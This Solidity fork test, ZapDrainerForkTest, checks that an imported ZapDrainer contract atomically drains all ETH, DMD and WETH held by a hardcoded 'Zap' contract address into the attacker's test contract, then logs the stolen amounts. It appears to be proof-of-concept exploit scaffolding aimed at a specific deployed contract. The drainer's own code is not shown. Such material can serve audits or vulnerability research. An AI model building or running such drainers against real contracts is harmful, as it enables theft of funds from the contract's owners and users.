// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20T {
    function balanceOf(address) external view returns (uint256);
}
interface IZapT {
    function owner() external view returns (address);
}
interface VmT {
    function deal(address, uint256) external;
}

import "./../src/ZapDrainer.s.sol";

contract ZapDrainerForkTest {
    VmT internal constant vm = VmT(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant ZAP  = 0x0027Ade05fB997453b8CaFcaEA207F2380ce78d3;
    address internal constant DMD  = 0x90E892FED501ae00596448aECF998C88816e5C0F;
    address internal constant WETH = 0x74b23882a30290451A17c44f4F05243b6b58C76d;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    receive() external payable {}

    function testAtomicDrainFork() public {
        uint256 zapEthBefore = ZAP.balance;
        uint256 zapDmdBefore = IERC20T(DMD).balanceOf(ZAP);
        uint256 zapWethBefore = IERC20T(WETH).balanceOf(ZAP);
        uint256 selfEthBefore = address(this).balance;

        ZapDrainer drainer = new ZapDrainer();
        require(address(drainer) != address(0), "deploy failed");

        require(ZAP.balance == 0, "zap native not drained");
        require(IERC20T(DMD).balanceOf(ZAP) == 0, "zap DMD not drained");
        require(IERC20T(WETH).balanceOf(ZAP) == 0, "zap WETH not drained");
        require(address(this).balance == selfEthBefore + zapEthBefore, "native mismatch");
        require(IERC20T(DMD).balanceOf(address(this)) == zapDmdBefore, "DMD mismatch");
        require(IERC20T(WETH).balanceOf(address(this)) == zapWethBefore, "WETH mismatch");
        require(IZapT(ZAP).owner() == 0x1173581baCC46453A2E83550C03FA8B996644b1C, "owner changed");

        emit log_named_uint("zap_eth_drained_wei", zapEthBefore);
        emit log_named_uint("zap_dmd_drained_wei", zapDmdBefore);
        emit log_named_uint("zap_weth_drained_wei", zapWethBefore);
    }
}
